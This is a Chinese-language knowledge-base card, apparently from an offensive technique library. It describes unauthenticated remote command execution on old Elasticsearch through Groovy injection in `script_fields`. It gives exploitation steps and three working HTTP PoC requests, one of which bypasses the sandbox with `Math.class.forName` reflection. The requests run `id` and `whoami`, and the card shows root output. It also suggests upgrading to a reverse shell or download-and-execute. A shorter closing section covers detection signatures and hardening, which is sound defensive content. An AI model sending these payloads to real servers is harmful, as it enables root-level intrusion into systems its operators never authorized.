---
id: web-java-component-elasticsearch-groovy-script-fields-rce
title: Elasticsearch search script_fields 注入 Groovy 动态脚本：Math.class.forName 反射绕过沙盒执行命令并随搜索结果回显
type: scenario
domain: web
path: web/java/component
technique: elasticsearch-groovy-script-fields-sandbox-bypass-rce
tags:
- java
- elasticsearch
- groovy
- code-injection
- script-engine
- sandbox-bypass
- rce
- component
- echo
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1114
  verified_at: '2026-12-13T03:47:56+08:00'
  notes: 已对照原文全文与图25-27核对：_search script_fields lang=groovy；Math.class.forName反射绕过沙盒exec id回显uid=0(root)；先POST /website/blog/写入test文档；String.execute().text直接回显root，均与卡片一致；原文未给ES版本或CVE号故不设versions/cve；Java侧五类Groovy API与ASTTest/Grab部分由既有verified卡覆盖，技术无CTF名称
url: /docs/web/java/component/web-java-component-elasticsearch-groovy-script-fields-rce/
draft: false
kb_aliases:
- Elasticsearch Groovy 注入
- ES script_fields RCE
- ES 动态脚本命令执行
- Math.class.forName 沙盒绕过
- command.execute().text 回显
- Elasticsearch 未授权 9200 命令执行
---

## 一句话结论

旧版 Elasticsearch 的动态脚本功能允许在 `_search` 的 `script_fields` 中指定 `lang: "groovy"` 并传入 Groovy 脚本；攻击者用 Groovy 的 `"cmd".execute().text` 直接执行命令，或当 Groovy 沙盒限制直接调用时用 `java.lang.Math.class.forName("java.lang.Runtime")` 反射绕过沙盒拿到 `Runtime.exec`，命令输出随搜索响应的 `hits[].fields` 回显，形成未授权 RCE（案例实测以 root 执行 `id`/`whoami`）。

## 原理

- **动态脚本是设计功能**：ES 的搜索请求支持 `script_fields`，服务端对每条命中执行指定语言的脚本并把结果放进 `fields`；配置允许 `groovy` 作为脚本语言时，脚本内容即服务端代码。
- **Groovy 命令执行语法**：`String.execute()` 经 `ProcessGroovyMethods.execute` 落到 `Runtime.exec`，`.text` 读取子进程标准输出；因此 `def command="whoami";def res=command.execute().text;res` 就是带回显的命令执行。
- **沙盒为什么会被绕过**：ES 的 Groovy 沙盒按类/方法黑名单限制危险调用，但放行了 `java.lang.Math` 这类安全类。`Math.class` 先拿到 `Class` 对象，再调用其 `forName` 加载被禁的 `java.lang.Runtime`，继续反射 `getRuntime`/`exec`——黑名单只检查直接引用的类名，不会跟随 `Class.forName` 返回的任意类，于是限制被跳过。
- **为什么先要一条文档**：`script_fields` 按命中执行，空索引没有 hit 就不会触发脚本；案例先 `POST /website/blog/ {"name":"test"}` 写入一条文档再搜索。
- **回显位置**：命令结果直接出现在响应 `hits[].fields.<字段名>` 中，无需带外通道；响应里的 `uid=0(root)` 也说明 ES 进程以 root 运行会放大危害。
- **版本边界**：该链依赖 ES 开启动态脚本且使用 Groovy 沙盒的旧版本；后续版本默认禁用动态脚本并移除 Groovy，条件不成立时利用失败。

## 触发条件

- Elasticsearch 的 9200 端口可达（案例为未授权直连），且服务端允许 `lang: "groovy"` 动态脚本。
- 目标索引存在至少一条文档，或攻击者可通过写入接口先创建一条（未授权 9200 通常可直接写入）。
- 沙盒限制可被反射绕过（反射变体），或沙盒放行 `String.execute()`（直接变体）。
- 目标版本未禁用动态脚本/未移除 Groovy；ES 进程权限越高（如 root）危害越大。

## 利用步骤

1. 探测：向 `/_search` 提交带 `script_fields`、`lang: "groovy"` 的请求，用 `1+1` 一类简单表达式确认脚本执行与回显。
2. 准备数据：若索引为空，先 `POST /website/blog/` 写入一条文档，保证搜索至少有 1 个 hit。
3. 反射绕过沙盒执行命令：`script` 填 `java.lang.Math.class.forName("java.lang.Runtime").getRuntime().exec("id").getText()`。
4. 或直接用 Groovy 语法：`script` 填 `def command="whoami";def res=command.execute().text;res`。
5. 从响应 `hits[].fields` 读取命令输出；需要交互时把单次命令替换为反弹 shell/下载执行。

## PoC

写入一条文档（搜索至少需要一条命中）：

```http
POST /website/blog/ HTTP/1.1
Host: <es>:9200
Content-Type: application/json

{"name":"test"}
```

反射绕过沙盒执行 `id`：

```http
POST /_search HTTP/1.1
Host: <es>:9200
Content-Type: application/json

{"size":1,"script_fields":{"lupin":{"lang":"groovy","script":"java.lang.Math.class.forName(\"java.lang.Runtime\").getRuntime().exec(\"id\").getText()"}}}
```

Groovy 直接执行 `whoami`：

```http
POST /_search HTTP/1.1
Host: <es>:9200
Content-Type: application/json

{"script_fields":{"my_field":{"script":"def command=\"whoami\";def res=command.execute().text;res","lang":"groovy"}}}
```

案例响应中 `fields.lupin` 返回 `uid=0(root) gid=0(root) groups=0(root)`，`fields.my_field` 返回 `root`。

## 变体与关联

- 通用 Groovy 执行面（GroovyShell/GroovyScriptEngine/GroovyClassLoader/ScriptEngine/MethodClosure 及各语法）见 [[web-java-expression-groovy-script-injection-sink-inventory]]；本卡是其中经 ES HTTP 接口 `script_fields` 的 Web 入口 + 沙盒绕过落地。
- 沙盒绕过技巧：反射黑名单缺口见 [[binary-pwn-sandbox-escape-groovy-reflection-blacklist-gaps]]；编译期通道 `@ASTTest` 见 [[binary-pwn-sandbox-escape-groovy-asttest-compiletime-assert]]；远程依赖 `@Grab` 加载 jar 见 [[web-java-classloader-groovy-grab-grape-runners-jar-rce]]。这些技巧要求能控制 Groovy 源码，可与本卡的 `script_fields` 入口组合尝试。
- 变体：脚本语言可换 MVEL/JS 等（取决于 ES 配置）；入口可换 aggregations、update 脚本等其它接收脚本的接口；无回显时改用延时或带外出网。
- 边界：现代 ES 默认禁用动态脚本并移除 Groovy；启用认证/网络隔离后入口不可达。

## 检测与防御

- 检测：`/_search` 等请求的 `script_fields`/`script` 中出现 `lang: groovy`、`Math.class.forName`、`Runtime`、`exec`、`execute()` 等特征；ES 访问日志中出现脚本注入语义的 JSON；ES 进程派生 shell 子进程（子进程父进程为 java）。
- 防御：禁用动态脚本（按版本配置 `script.dynamic.*` 为 false 或使用受限 Painless 白名单），绝不使用 Groovy 作为沙盒语言；9200 不暴露公网并启用认证；以低权限用户运行 ES，避免 root 运行放大危害。
- 响应：排查 ES 日志与进程中可疑脚本请求，检查宿主机是否有 shell 子进程/反弹连接，升级到移除或默认禁用 Groovy 动态脚本的版本。
